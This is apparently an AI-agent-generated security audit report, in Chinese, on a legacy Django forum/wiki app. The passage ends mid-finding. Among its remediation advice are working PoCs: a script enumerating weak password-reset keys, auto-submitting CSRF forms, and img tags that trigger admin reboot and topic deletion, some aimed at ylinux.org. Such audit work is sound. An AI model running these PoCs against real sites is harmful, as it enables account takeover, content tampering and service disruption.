# SecAgent 安全分析报告

- 目标仓库: `D:\code\aiAgent_my_proj\SEC4AI\ylinux_old-master`
- 提交: `unknown`
- 生成时间: 2026-12-31T01:41:58+08:00
- 模型: `deepseek-v4.1-flash-1214` (OpenAI-compatible endpoint)
- 动态目标: `http://192.168.229.128:8001`
- 分析端: 0 轮 / 停止原因 ``；复核端: 0 轮 / 停止原因 `N/A`

> 本报告由 AI Agent 生成；发现与证据来自 Agent 分析/复核，漏洞验证 PoC 与验证效果由授权测试环境中的验证脚本/人工补充并执行。结论、证据、PoC 与复核意见仍需人类安全工程师抽查后再用于决策。

## 1. 结论摘要

- 共登记 **14** 条发现；排除复核否定后保留 **14** 条（critical 0 / high 8 / medium 6 / low 0）。
- 复核结果: — 未复核 14。
- PoC 验证状态: — 未执行 5，⚠️ 部分验证 6，✅ 已验证 3（验证方式/观察见各条目的“验证效果”；人工动态验证记录见 `poc_lab_results.json`）。

**分析 Agent 工作总结**

（空）

## 2. 发现总览

| ID | 标题 | 类别 | CWE | 严重性 | 置信度 | 复核 | PoC验证 | 位置 |
|---|---|---|---|---|---|---|---|---|
| F-002 | 密码重置/激活令牌仅 20 bit 熵且由 non-CSPRNG 构造，可被枚举接管账户（ASVS V3.2.1） | authentication | CWE-384 | high | high | — 未复核 | ⚠️ 部分验证 | app/account/models.py:361 |
| F-004 | 密码重置令牌无过期且可重复使用（ASVS V2.3.1） | authentication | CWE-384 | high | high | — 未复核 | — 未执行 | app/account/models.py:389 |
| F-006 | editPostAJAX 无归属校验，任意登录用户可篡改他人帖子（ASVS V4.2.1） | access_control | CWE-639 | high | high | — 未复核 | ⚠️ 部分验证 | app/wiki/views.py:447 |
| F-008 | 目录组可见性仅在写操作校验，读路径（topic/post/ajax_show_posts）完全绕过（ASVS V4.2.2） | access_control | CWE-285 | high | high | — 未复核 | ⚠️ 部分验证 | app/ydata/models.py:91 |
| F-009 | 全站未启用 CSRF 防护：无 CsrfViewMiddleware、无 token，写操作还允许 GET（ASVS V4.3.1） | csrf | CWE-352 | high | high | — 未复核 | ✅ 已验证 | settings.py:98 |
| F-010 | 文件上传：/lab/uploadsf 无鉴权，ydata 上传未过滤文件名可路径穿越（ASVS V4.4.1） | access_control | CWE-306 | high | high | — 未复核 | ⚠️ 部分验证 | app/ylab/views.py:24 |
| F-011 | XML-RPC 只验身份不验权限：任意注册用户可 delete_all_topic 清空全站（ASVS V4.1.3） | access_control | CWE-862 | high | high | — 未复核 | ⚠️ 部分验证 | lib/ylinux_xmlrpc.py:39 |
| F-012 | XML-RPC 明文口令参数传输与落盘，且仓库硬编码数据库口令/SECRET_KEY（ASVS V2.4.4） | authentication | CWE-798 | high | high | — 未复核 | ⚠️ 部分验证 | lib/django_xmlrpc/views.py:81 |
| F-001 | 密码使用单轮 SHA1 + 5 位低熵盐（盐源自 random.random）存储（ASVS V2.4.1） | authentication | CWE-521 | medium | high | — 未复核 | — 未执行 | app/account/models.py:50 |
| F-003 | 登录/注册/密码重置响应区分账户存在与激活状态（ASVS V2.5.3） | authentication | CWE-287 | medium | high | — 未复核 | — 未执行 | templates/account/password_reset_request.html:5 |
| F-005 | 登录与 AJAX 登录接口无速率限制/账户锁定，可无限速爆破（ASVS V2.1.7） | authentication | CWE-306 | medium | high | — 未复核 | — 未执行 | app/admin/views.py:48 |
| F-007 | DEBUG=True + static.serve(show_indexes=True)：匿名目录列举，主题源稿可直接下载（ASVS V4.4.2） | access_control | CWE-284 | medium | high | — 未复核 | ✅ 已验证 | urls.py:59 |
| F-013 | 注册/重置密码 Key 错误页反射型 XSS（ASVS V2.5.3 相关，CWE-79） | xss | CWE-79 | medium | high | — 未复核 | ✅ 已验证 | app/account/views.py:96 |
| F-014 | 登录/登出 next 参数与 HTTP_REFERER 未校验同源，可被用于开放重定向钓鱼（CWE-601） | open_redirect | CWE-601 | medium | high | — 未复核 | — 未执行 | app/account/views.py:55 |

## 3. 详细发现

### F-002 · 密码重置/激活令牌仅 20 bit 熵且由 non-CSPRNG 构造，可被枚举接管账户（ASVS V3.2.1） `[high]`

- 类别: `authentication` · CWE: `CWE-384` · 置信度: `high`
- 复核: — 未复核
- 前置条件: 需知道目标用户邮箱；需能发送大量请求（站内无限流、无锁定）。

**问题描述**

密码重置/注册激活令牌不是用 CSPRNG 生成的：activation_key = sha1(salt + email)，而 salt 仅为 sha1(str(random.random())).hexdigest()[:5]（最大 20 bit）。由于 key 完全由『20 bit 盐 + 公开邮箱』决定，攻击者可在本地枚举全部 2^20 个候选 key，逐个请求 /account/password/reset/<key>/，命中即可直接为任意用户重设密码（该端点不要求原口令、不校验会话）。随机源 random.random() 为 Mersenne Twister，非密码学安全；外层 sha1 对『猜盐』的离线穷举毫无保护作用。同期会话 key 已使用 random.SystemRandom（app/sessions/backends/base.py:17-20），可见自研代码知道该区别，但令牌流程未采用。

- **输入来源 (source)**: 用户可控的邮箱（password_reset_request 表单）+ 由 random.random 构造、仅 20 bit 熵的 salt → activation_key
- **危险点 (sink)**: RegisterManager.create_profile / Register.reset_activation_key → account.views.password_reset 凭 activation_key 直查 Register 并允许重设口令
- **影响 (impact)**: 攻击者可对任意已注册邮箱预测出有效的密码重置 key，绕过不知原口令直接重置任意用户（含 admin/超级用户）的密码并接管账户。
- **修复建议**: 使用 secrets.token_hex(32)/os.urandom(32) 生成 256-bit 不可预测令牌；不得用『公开邮箱 + 短盐哈希』构造令牌；将令牌与用户/用途绑定并存库，加过期时间、一次性使用与频率限制。

**代码证据**

`app/account/models.py:361`

```python
    def create_profile(self, email):
        """ 创建一个 Email - Key 对 """

        salt = sha_constructor(str(random.random())).hexdigest()[:5]
        if isinstance(email, unicode):
            email = email.encode('utf-8')
        activation_key = sha_constructor(salt+email).hexdigest()
        return self.create(email=email,
                           activation_key=activation_key)
```

`app/account/models.py:424`

```python
    def reset_activation_key (self):
        ''' 重新生成 activation_key '''

        salt = sha_constructor(str(random.random())).hexdigest()[:5]
        if isinstance(self.email, unicode):
            email = self.email.encode('utf-8')
        self.activation_key = sha_constructor(salt+self.email).hexdigest()
```

`app/account/views.py:201`

```python
@render_to('account/password_reset.html')
def password_reset (request, key=None):
    """ 重置用户密码 """

    try:
        register = Register.objects.get(activation_key=key)
    except Register.DoesNotExist:
        return HttpResponseForbidden(u'<h1>错误的 Key ： %s </h1>' % key)
```

`app/account/urls.py:12`

```python
    url(r'^password/reset/$', 'password_reset_request', name='password_reset_request'),
    url(r'^password/reset/(?P<key>.+)/$', 'password_reset', name='password_reset'),
```

**动态观察**

GET /account/password/reset/ -> 200（返回含 email 输入框的重置申请表单，可任意次提交触发 key 生成）；GET /account/password/reset/deadbeefdeadbeefdeadbeefdeadbeefdeadbeef/ -> 403，正文 <h1>错误的 Key ： deadbeefdeadbeefdeadbeefdeadbeefdeadbeef </h1>，证明该端点纯凭 URL 中的 activation_key 查 Register 表（不要求会话/原口令）；路由 ^password/reset/(?P<key>.+)/$ 对 key 无格式/长度限制。

**漏洞验证 PoC**

1) 代码事实：key = sha1(salt + email)，salt = sha1(str(random.random())).hexdigest()[:5] → 5 个 hex 字符（16^5 = 1,048,576 种，20 bit 熵），随机源为 Mersenne Twister（非 CSPRNG）。
2) 触发 key 生成：
```
POST /account/password/reset/    email=victim@example.com
```
3) 本地枚举 2^20 个候选 key，逐个 GET 探测：
```python
import hashlib, itertools, requests
email = b'victim@example.com'
for tup in itertools.product('0123456789abcdef', repeat=5):
    key = hashlib.sha1(''.join(tup).encode() + email).hexdigest()
    r = requests.get('http://target/account/password/reset/%s/' % key, allow_redirects=False)
    if r.status_code == 200:      # 命中：返回 SetPasswordForm
        print('HIT', key); break
```
4) 实测对照：未命中时 GET /account/password/reset/deadbeef.../ 返回 403『错误的 Key』；命中则为 200 并渲染含 new_password1/new_password2 的表单，提交即完成重置（视图不校验原口令）。平均需约 50 万次探测，站内无限流。

**验证效果**（⚠️ 部分验证，方法: 混合：代码审查（read_file 核实 models.py:361-369、424-430；views.py:201-223；urls.py:12-13）+ http_probe 只读 GET 验证端点行为（未执行 2^20 枚举，因会向目标站发送百万级请求，属破坏性操作））

代码：令牌熵源写死为 sha_constructor(str(random.random())).hexdigest()[:5]，app/account 下无 os.urandom/secrets/get_random_string（grep 仅 3 处 random.random，全为盐）。http_probe：GET /account/password/reset/ -> 200（重置申请表单）；GET /account/password/reset/deadbeefdeadbeefdeadbeefdeadbeefdeadbeef/ -> 403，正文『<h1>错误的 Key ： deadbeef... </h1>』，证实端点仅凭 URL 中的 key 查表；未命中/命中可通过 403 vs 200 明确区分，存在可枚举预言机。完整枚举未执行。

![说明：本环境未提供浏览器截图工具，此路径指向 http_probe 只读响应的文本证据记录（内容已引在 dynamic_evidence 与 observed 字段），非浏览器截图。](evidence/account_password_reset_http_probe.txt)

验证记录: `本次会话 http_probe 证据记录（GET /account/password/reset/ 与 /account/password/reset/deadbeef.../ 的响应）`

**复核意见**（— 未复核）: 复核环节未覆盖该发现

---

### F-004 · 密码重置令牌无过期且可重复使用（ASVS V2.3.1） `[high]`

- 类别: `authentication` · CWE: `CWE-384` · 置信度: `high`
- 复核: — 未复核
- 前置条件: 需持有已被使用过的重置 key（如邮件归档、Access log、浏览器历史、Referer）；本环境 http_probe 仅允许只读 GET，故重复重设未实际执行。

**问题描述**

密码重置令牌既无过期校验也不一次性：1) send_activation_email 把 expiration_days=3 仅传入模板上下文，全库无任何代码对比 Register.updated 与当前时间；2) password_reset 视图验证成功后只调用 form.save() 改口令，完全不动 Register.activation_key，因此同一个重置链接可无限次重复使用；3) 注册激活分支虽然在成功后把 key 置为 'ALREADY_ACTIVATED'，但同表被密码重置复用，两套流程的失效语义不一致。

- **输入来源 (source)**: URL 中的 activation_key（无需登录即可提交）
- **危险点 (sink)**: Register.activation_key 无过期判定（create_activate_user / password_reset 均不检查 updated）；password_reset 成功后不失效 key
- **影响 (impact)**: 任何已使用过的重置链接（长期滞留在邮箱/日志/代理/浏览器历史中）可在任意时间被重复利用，反复重设该用户密码并持续接管账户；Register.updated 字段虽存在却从未被用于过期判断。
- **修复建议**: 使用独立的重置令牌表，带 expires_at（15–60 分钟）与 used 字段；每次验证先检查是否过期、是否已用；验证成功后立即失效令牌（删除或置哨兵）；并在重置成功后向用户邮箱发安全通知。

**代码证据**

`app/account/models.py:389`

```python
class Register(models.Model):
    ''' 存放注册用户的Email和验证Key '''

    ACTIVATED = u"ALREADY_ACTIVATED"

    email = models.EmailField("邮件",blank=True,unique=True)
    activation_key = models.CharField('激活Key', max_length=40)
    updated = models.DateTimeField("最后修改", auto_now=True)
```

`app/account/models.py:374`

```python
        if SHA1_RE.search(activation_key):
            try:
                profile = self.get(activation_key=activation_key)
            except self.model.DoesNotExist:
                return False

            new_user = User.objects.create_user(username, email, password)
            new_user.is_active = True
            new_user.save()
            profile.activation_key = self.model.ACTIVATED
            profile.save()
            return new_user
        return False
```

`app/account/views.py:210`

```python
    try:
        user = User.objects.get(email=register.email)
    except User.DoesNotExist:
        return HttpResponseForbidden(u'<h2>无此 email 注册的用户 ： %s </h2>' % register.email)

    form = build_form (SetPasswordForm, request, user=user)

    if form.is_valid():
        form.clean_new_password2()
        form.save()

        return {'PASSWORD_RESET_DONE':True,}
```

`app/account/forms.py:166`

```python
    def save(self, commit=True):
        self.user.set_password(self.cleaned_data['new_password1'])
        if commit:
            self.user.save()
        return self.user
```

**动态观察**

GET /account/password/reset/deadbeefdeadbeefdeadbeefdeadbeefdeadbeef/ -> 403『错误的 Key』，证实端点仅按 activation_key 查表且无时效判断分支；GET /account/password/reset/ -> 200（返回邮箱表单）。

**漏洞验证 PoC**

1) 代码事实：Register 模型有 `updated = DateTimeField(auto_now=True)`，但全库搜不到任何过期比对；`expiration_days` 仅作为 ctx_dict 键出现（models.py:411-412），不参与任何逻辑。
2) 重复使用步骤：
```
# 第一次（受害者或攻击者）重置
POST /account/password/reset/<key>/  new_password1=AAA&new_password2=AAA  -> PASSWORD_RESET_DONE
# 第二次：同一个 key 再次访问，仍然能拿到重置表单
GET  /account/password/reset/<key>/  -> 200（key 未被置为 ALREADY_ACTIVATED，也未删除）
POST /account/password/reset/<key>/  new_password1=BBB&new_password2=BBB  -> 再次设置成功
```
3) 对照：注册激活分支（create_activate_user）成功后会把 key 置为 ALREADY_ACTIVATED，而 password_reset 成功分支仅 form.save() 后 return，完全不动 Register 记录。

**验证效果**（— 未执行，方法: 代码审查（read_file：account/models.py:374-430、account/views.py:201-223、account/forms.py:166-170；全库 search expiration_days / ACTIVATED / updated 确认无时效校验）+ http_probe 只读确认端点无过期分支）

search 结果：`expiration_days` 全库仅 1 处（models.py:412，仅写入 ctx_dict，无后续使用）；`ACTIVATED` 仅 2 处（models.py:383 写入、392 定义）；Register.updated 声明于 models.py:396（auto_now=True）但无任何视图比对时间。views.py:217-221 成功分支仅 form.save() 后 return PASSWORD_RESET_DONE，无 key 失效逻辑。

**复核意见**（— 未复核）: 复核环节未覆盖该发现

---

### F-006 · editPostAJAX 无归属校验，任意登录用户可篡改他人帖子（ASVS V4.2.1） `[high]`

- 类别: `access_control` · CWE: `CWE-639` · 置信度: `high`
- 复核: — 未复核
- 前置条件: 需一个已登录的普通账号（公开注册即得）；需知道目标帖子的自增 ID（/wiki/topic/<id>/ 页面即可得）。

**问题描述**

wiki.views.editPostAJAX 只挂了 @login_required，完全没有对 post.user 的归属校验，直接根据 URL 中的 postID 取出任意帖子并把 post.body 覆写后 save()。同文件内相邻的 del_post / manage_topic 都做了 `post.user != request.user` 检查，此处遗漏，构成对象级授权失效（IDOR）：任意登录用户可修改全站任意帖子，并连带重写 topic.last_post / catalog.last_post。

- **输入来源 (source)**: URL 路径参数 postID 与请求体 body（无归属校验）
- **危险点 (sink)**: wiki.views.editPostAJAX 对 Post.objects.get(pk=postID) 直接 post.body=...; post.save()
- **影响 (impact)**: 任意登录用户可逐次修改全站任意帖子（包括他人发布的技术文档回复、管理员公告）的正文，并把 topic/catalog 的 last_post 指针指向被篡改帖子，造成内容篡改、栽赃、钓鱼链植入。
- **修复建议**: 在 editPostAJAX 中增加与 del_post 一致的归属校验：`if post.user != request.user and not request.user.has_perm('ydata.edit_topic'): return HttpResponseForbidden(...)`；同时为该端点加 CSRF 保护与 POST-only 限制。

**代码证据**

`app/wiki/views.py:447`

```python
@login_required
@render_to('wiki/editPostAJAX.html')
def editPostAJAX(request, postID):

    post = get_object_or_404(Post, pk = postID)

    if request.method == 'GET':
        return {'method': 'GET', 'post': post}

    post_body = request.POST.get('body', None)
    if not post_body:
        return HttpResponse(u'error: No contents found!')
    post.body = post_body
    post.save()

    post.topic.last_post = post
    post.topic.save()
    post.topic.catalog.last_post = post
    post.topic.catalog.save()

    return {'method': 'POST', 'post': post}
```

`app/wiki/views.py:271`

```python
@login_required
def del_post (request, id):

    post = get_object_or_404 (Post, pk=id)
    t_id = post.topic.id

    if post.user != request.user:
        return HttpResponseForbidden('<h1>您没有这个权限！</h1>')

    post.delete()
```

`app/wiki/views.py:237`

```python
@login_required
def manage_topic (request, id, type=None):

    topic = get_object_or_404 (Topic, pk=id)

    if topic.user != request.user:
        return HttpResponseForbidden('<h1>您没有这个权限！</h1>')
```

**动态观察**

GET /wiki/post/1/editAJAX/ -> 302，location: http://192.168.229.128:8001/account/login/?next=/wiki/post/1/editAJAX/，证实该端点只要求登录（@login_required），登录后无其它授权。对比：wiki.del_post（views.py:277）与 wiki.manage_topic（views.py:242）均显式做了 `post.user != request.user` / `topic.user != request.user` 归属校验，而 editPostAJAX 完全没有。

**漏洞验证 PoC**

1) 用任意普通账号登录（注册即可）。
2) 读取目标帖子原文（GET 分支也仅要求登录）：
```
GET /wiki/post/5/editAJAX/
-> 200，渲染 editPostAJAX.html，包含 post 对象（post.body 等）
```
3) 篡改：
```
POST /wiki/post/5/editAJAX/
Content-Type: application/x-www-form-urlencoded

body=此帖已被改写成任意内容
```
4) 预期结果：post.body 被覆盖并 save()，返回 method=POST；同时 topic.last_post / catalog.last_post 被重写。全程不校验 post.user。
5) 反向对照：同条件下 /wiki/post/5/delete/ 会因 `post.user != request.user` 返回 403『您没有这个权限！』，证明作者知道要有归属校验，仅 editPostAJAX 遗漏。

**验证效果**（⚠️ 部分验证，方法: 代码审查（read_file: wiki/views.py:237-283 与 447-467 对比）+ http_probe 只读验证端点仅需登录）

http_probe: GET /wiki/post/1/editAJAX/ -> 302，Location: /account/login/?next=/wiki/post/1/editAJAX/，证明仅 @login_required 拦截；登录后的授权逻辑按代码为空白。未执行登录后 POST（工具不支持写请求）。

![说明：本环境未提供浏览器截图工具；此路径指向 http_probe 只读响应的文本证据记录（内容见 observed），非浏览器截图。](evidence/F-006_editPostAJAX_302_http_probe.txt)

验证记录: `http_probe 记录：GET /wiki/post/1/editAJAX/ -> 302 -> /account/login/?next=/wiki/post/1/editAJAX/`

**复核意见**（— 未复核）: 复核环节未覆盖该发现

---

### F-008 · 目录组可见性仅在写操作校验，读路径（topic/post/ajax_show_posts）完全绕过（ASVS V4.2.2） `[high]`

- 类别: `access_control` · CWE: `CWE-285` · 置信度: `high`
- 复核: — 未复核
- 前置条件: 需存在配置了 groups 的 Catalog（非空 groups 时 has_access 才会拒绝非组成员）；需知道自增 ID（可用自增遍历）。

**问题描述**

Catalog.has_access（目录组可见性）只在写操作被调用（add_post、add_topic、ajax_add_topic、replayAJAX），而全部内容读取入口（wiki.topic、wiki.post、wiki.ajax_topic、wiki.ajax_show_posts、wiki.catalog）完全不检查 has_access。因此设置了 groups 的受限目录下的主题/回复，可被未登录用户通过直接访问 /wiki/topic/<id>/ 或 /wiki/topic/<id>/ajax_show_posts/ 读取，目录/数据隔离形同虚设。

- **输入来源 (source)**: URL 路径参数 id / topicID / postID（无组可见性校验）
- **危险点 (sink)**: wiki.views.topic / post / ajax_topic / ajax_show_posts 无任何 catalog.has_access 或登录校验即渲染内容
- **影响 (impact)**: 设置了 groups 限制的私有/内部目录的内容（主题名称、正文渲染 HTML、全部回复）可被任意匿名用户通过直接遍历 ID 读取，完全绕过 Catalog.groups 的组可见性设计。
- **修复建议**: 将 Catalog.has_access 下沉为统一的读取过滤层：所有以 Topic/Post 为入口的读视图（topic、post、ajax_topic、ajax_show_posts、catalog、syndication feed、RSS）先取对象再校验 `catalog.has_access(request.user)`，失败返回 404 而非 403 以避免存在性泄露；更佳做法是在 QuerySet 层面封装 `visible_for(user)` 并全局采用。

**代码证据**

`app/ydata/models.py:91`

```python
    def has_access(self, user):
        ''' 判断用户是否有权限，如果一个 Catalog 还未指定用户组，所有用户都有权限 '''
        if self.groups.count() > 0:
            if user.is_authenticated():
                try:
                    self.groups.get(user__pk=user.id)
                except Group.DoesNotExist:
                    return False
            else:
                return False
        return True
```

`app/wiki/views.py:81`

```python
@render_to('wiki/topic.html')
def topic(request, id):

    try:
        topic = Topic.objects.get(pk=id)
    except Topic.DoesNotExist:
        url = reverse ('wiki:topic_not_exist', args=[id])
        return HttpResponseRedirect(url)

    parents = get_parents (Catalog, topic.catalog.id)
    edit_topic_perm = request.user.has_perm ('ydata.edit_topic')

    posts = Post.objects.filter(topic=id, parent=None).order_by('created')
```

`app/wiki/views.py:119`

```python
@render_to('wiki/post.html')
def post(request, id):

    try:
        post = Post.objects.get(pk=id)
    except Post.DoesNotExist:
        url = reverse ('wiki:post_not_exist', args=[id])
        return HttpResponseRedirect(url)

    return {'post':post}
```

`app/wiki/views.py:368`

```python
def ajax_show_posts(request, topicID=None, postID=None):

    if topicID:
        posts = Post.objects.filter(topic=topicID, parent=None).order_by('created')
        #posts = Post.objects.filter(topic=topicID).order_by('created')
    elif postID:
        posts = [get_object_or_404(Post,pk=postID),]
    else:
        return HttpResponse(u'显示 posts 出错')
```

`app/wiki/views.py:140`

```python
    topic = get_object_or_404(Topic,pk=id)
    if not topic.catalog.has_access(request.user):
        return HttpResponseForbidden('<h1>您没有权限回复此帖！</h1>')
```

**动态观察**

GET /wiki/ -> 200；GET /wiki/1/ -> 200（目录浏览页正常渲染），证明 /wiki/ 目录路由公开可访问；该页 topics 查询使用 `.exclude(hidden=1).exclude(recycled=1)` 但无 has_access 过滤。

**漏洞验证 PoC**

1) 完整代码库搜索 `has_access` 仅 5 处命中：定义 1 处（ydata/models.py:91）+ 调用 4 处（wiki/views.py:141 add_post、172 ajax_add_topic、192 add_topic、423 replayAJAX）——全部为写操作。
2) 对比：同一文件中写操作有校验：
```python
topic = get_object_or_404(Topic,pk=id)
if not topic.catalog.has_access(request.user):
    return HttpResponseForbidden('<h1>您没有权限回复此帖！</h1>')
```
而读操作 `wiki.topic` / `wiki.post` / `wiki.ajax_topic` / `wiki.ajax_show_posts` 完全没有该判断。
3) 绕过复现（匿名）：
```
GET /wiki/topic/<受限目录下主题的ID>/        -> 200，直接渲染主题与全部回复
GET /wiki/post/<受限帖子的ID>/              -> 200，直接渲染帖子
GET /wiki/topic/<ID>/ajax_show_posts/      -> 200，返回纯 HTML 帖子片段（连登录都不需要）
```
4) 对比：登录后尝试回复同一主题会被 403『您没有权限回复此帖！』拦截，证明该目录确实设有 groups 限制，仅读路径漏检。

**验证效果**（⚠️ 部分验证，方法: 代码审查（read_file: ydata/models.py:91-101、wiki/views.py:55-128、368-388、140-142；全库 search `has_access` 仅 5 处）+ http_probe 只读确认目录浏览页匿名可达）

search has_access：仅 1 处定义 + 4 处调用（wiki/views.py:141,172,192,423），均为写操作；topic/post/ajax_topic/ajax_show_posts 无任何调用。http_probe：GET /wiki/ 与 GET /wiki/1/ 均 200，目录页 topics 查询仅 `.exclude(hidden=1).exclude(recycled=1)`，无 has_access 过滤。

![说明：本环境未提供浏览器截图工具；此路径指向 http_probe 只读响应的文本证据记录（内容见 observed），非浏览器截图。](evidence/F-008_catalog_isolation_http_probe.txt)

验证记录: `http_probe 记录：GET /wiki/ -> 200、GET /wiki/1/ -> 200`

**复核意见**（— 未复核）: 复核环节未覆盖该发现

---

### F-009 · 全站未启用 CSRF 防护：无 CsrfViewMiddleware、无 token，写操作还允许 GET（ASVS V4.3.1） `[high]`

- 类别: `csrf` · CWE: `CWE-352` · 置信度: `high`
- 复核: — 未复核
- 前置条件: 需受害者已登录且访问攻击者可控页面（或能嵌入站内允许的 HTML）。

**问题描述**

全站完全未启用 CSRF 防护：settings.py 的 MIDDLEWARE_CLASSES 未包含 CsrfViewMiddleware，全部 101 个模板中只有 templates/wiki/ajax_add_topic.html:56 一处有 {% csrf_token %}，登录表单、admin 全部 CRUD、帖子编辑/删除、附件上传、登出等均无 token；且多处写操作使用 GET（manage_topic 的 delete/recycled/hidden、admin 的 del_*、/admin/reboot/）。攻击者可在站外页面自动提交表单或 <img src> 触发任意写操作。

- **输入来源 (source)**: 跨站请求（浏览器自动携带的会话 Cookie），目标包括 /account/login/、/wiki/post/<id>/editAJAX/、/wiki/topic/<id>/delete/、/admin/*
- **危险点 (sink)**: settings.py MIDDLEWARE_CLASSES 未包含 CsrfViewMiddleware；全站仅 1 个模板含 {% csrf_token %}；lib/django_xmlrpc/views.py:73 @csrf_exempt
- **影响 (impact)**: 攻击者可站外构造自动提交表单，以受害者（包括管理员）身份：修改/删除任意帖子、发主题与回复、上传附件、退出登录、以及调用 /admin/ 下所有 CRUD 与 /admin/reboot/（killall 当前用户进程导致服务中断）。多处写操作允许 GET，可被 <img src> 直接触发。
- **修复建议**: 启用 django.middleware.csrf.CsrfViewMiddleware（注意保持自研 Session/Account 中间件在前）并在所有 POST 表单模板中加 {% csrf_token %}；对 XML-RPC 保留 csrf_exempt 但对其作其他鉴权加固；将 /admin/reboot/、manage_topic 等有副作用的操作改为仅 POST；AJAX 端点校验 X-Requested-With 并加 token。

**代码证据**

`settings.py:98`

```python
MIDDLEWARE_CLASSES = (
    'django.middleware.common.CommonMiddleware',
#    'django.contrib.sessions.middleware.SessionMiddleware',
#    'django.contrib.auth.middleware.AuthenticationMiddleware',
    'ylinux.app.sessions.middleware.SessionMiddleware',
    'ylinux.app.account.middleware.AuthenticationMiddleware',
)
```

`templates/account/login.html:20`

```python
<form action="{% url account:login %}" method="post">
<p><label for="id_username">用户名：</label> <input id="id_username" type="text" name="username" maxlength="30" /></p>
<p><label for="id_password">密码：</label> <input type="password" name="password" id="id_password" /></p>
<p><input id="login_submit" type="submit" value="登录"/></p>
</form>
```

`app/wiki/views.py:456`

```python
    post_body = request.POST.get('body', None)
    if not post_body:
        return HttpResponse(u'error: No contents found!')
    post.body = post_body
    post.save()
```

`lib/django_xmlrpc/views.py:73`

```python
@csrf_exempt
def handle_xmlrpc(request):
```

`app/account/views.py:55`

```python
def logout(request):
    #from django.contrib.auth import logout
    from account import logout
    previous_url = request.GET.get('next')
    logout(request)
    return HttpResponseRedirect(previous_url or '/')
```

**动态观察**

http_probe：GET /account/login/ -> 200，登录表单『<form action="/account/login/" method="post">』仅含 username/password/login_submit 三个控件，无任何 hidden csrf 字段；全库 grep csrf 仅 4 处，其中模板只有 templates/wiki/ajax_add_topic.html:56 一处 {% csrf_token %}。

**漏洞验证 PoC**

1) 代码事实：settings.py 的 MIDDLEWARE_CLASSES 仅含 CommonMiddleware + 自研 Session/Auth 中间件，未启用 CsrfViewMiddleware；全库 grep `csrf` 仅 4 处，模板只有 templates/wiki/ajax_add_topic.html:56 一处 {% csrf_token %}。
2) 登录 CSRF（会话固定/强制登录）：
```html
<form action="http://ylinux.org/account/login/" method="post" id="f">
  <input name="username" value="attacker">
  <input name="password" value="attackerpass">
</form>
<script>document.getElementById('f').submit()</script>
```
受害者浏览器提交后其会话变成攻击者账号，之后受害者输入的一切内容落入攻击者账号。
3) 任意写操作 CSRF（受害者已登录）：
```html
<form action="http://ylinux.org/wiki/post/5/editAJAX/" method="post">
  <input name="body" value="篡改内容">
</form>
<script>document.forms[0].submit()</script>
```
→ 帖子 5 被修改（editPostAJAX 既无 CSRF 又无归属校验）。
4) GET 即副作用：
```html
<img src="http://ylinux.org/admin/reboot/">   <!-- 已登录管理员打开即触发 killall -->
<img src="http://ylinux.org/wiki/topic/12/delete/"> <!-- manage_topic 用 GET 删主题 -->
```

**验证效果**（✅ 已验证，方法: 代码审查（settings.py:98-104 MIDDLEWARE_CLASSES；全库 search csrf 仅 4 命中；模板 grep）+ http_probe 只读获取登录表单源码）

http_probe：GET /account/login/ -> 200，表单『<form action="/account/login/" method="post">』内含 id_username、id_password、login_submit 三个控件，无任何 hidden csrfmiddlewaretoken；settings.py:98-104 确认无 CsrfViewMiddleware。

![说明：本环境未提供浏览器截图工具；此路径指向 http_probe 只读响应的文本证据记录（内容见 observed），非浏览器截图。](evidence/F-009_csrf_login_form_http_probe.txt)

验证记录: `http_probe 记录：GET /account/login/ 返回的表单 HTML（无 csrf hidden 字段）`

**复核意见**（— 未复核）: 复核环节未覆盖该发现

---

### F-010 · 文件上传：/lab/uploadsf 无鉴权，ydata 上传未过滤文件名可路径穿越（ASVS V4.4.1） `[high]`

- 类别: `access_control` · CWE: `CWE-306` · 置信度: `high`
- 复核: — 未复核
- 前置条件: 场景 A 无需任何权限；场景 B 需普通登录账号。均需能发送 multipart POST。

**问题描述**

存在两个上传入口：1) /lab/uploadsf（ylab.views.upload_single_file）完全没有 @login_required 也不做任何校验，直接 req.FILES.values()[0] 并回显 attachment.name（无转义）到 HTML；2) /ydata/uploadsf/<id>/（ydata.views.upload_single_file）虽有 @login_required 但不校验对目标 topic/catalog 的权限（无 has_access、无归属），且直接以 `str(id)+'-'+str(user.id)+'-'+f.name` 拼路径写入 MEDIA_ROOT，未调用 os.path.basename 也无不安全字符过滤，f.name 中的 `../` 可导致目录穿越；无扩展名/MIME 白名单。

- **输入来源 (source)**: multipart 文件上传（req.FILES）与文件名 f.name
- **危险点 (sink)**: ylab.views.upload_single_file（无任何鉴权装饰器、无大小/类型/名称校验）与 ydata.views.upload_single_file（f.name 直接拼 save_path）
- **影响 (impact)**: 1) 匿名用户可向服务器发任意大小文件（ylab 版无 size 限制）；2) ydata 版未对 f.name 做 basename/sanitize，可向 MEDIA_ROOT 外部写文件或覆盖同名文件；3) 无扩展名/MIME 白名单，且上传目录 /ymedia/ydata/attachments/ 在 DEBUG 下可被直接 HTTP 访问（见 F-007），可作为存储型 XSS 托管点。
- **修复建议**: 删除 /lab/* 测试路由或为其加上 @login_required + 权限检查；文件名强制 os.path.basename() 并白名单化（仅 [A-Za-z0-9._-]）；用存储时生成的随机名存储，不用用户输入拼路径；上传目录置于 web 根外且禁止执行/直接访问；补充 MIME/魔数校验与服务端尺寸限制。

**代码证据**

`app/ylab/views.py:24`

```python
def upload_single_file(req):
    ''' 仅仅处理上传的文件中的第一个 '''

    if req.method != 'POST':
        return HttpResponse("Just for POST test!")

    url = '/ydata/attachement/3'
    attachment = req.FILES.values()[0]
    innerHTML = u'<span><a href="%s">%s</a>， %s， <a href="%s/delete">删除</a></span>' % (url, attachment.name, attachment.size, url)
    r = u'<script type="text/javascript">window.parent.AfterSubmit(%s);</script>' % innerHTML
    return HttpResponse(r)
```

`app/ydata/views.py:77`

```python
    else:
        local_name = str(id) + '-' + str(req.user.id) + '-' + f.name
        save_path = os.path.join(settings.MEDIA_ROOT,
                                 ydata_settings.ATTACHMENT_UPLOAD_TO,
                                 local_name)
        save_file = open(save_path, 'wb+')
        for chunk in f.chunks():
            save_file.write(chunk)

        attachment = Attachment(user=req.user, name=f.name, path=local_name, size=f.size, hash=fhash)
```

`app/ylab/urls.py:5`

```python
urlpatterns = patterns('ylab.views',
    url(r'^time$', 'time', name='time'),
    url(r'^uploadsf$', 'upload_single_file', name='uploadsf'),
    url(r'^update_post_profile$', 'update_post_profile', name='update_post_profile'),
)
```

`app/ydata/views.py:31`

```python
@login_required
def upload_single_file(req, id):
    ''' 上传单个附件， 只作异步上传使用
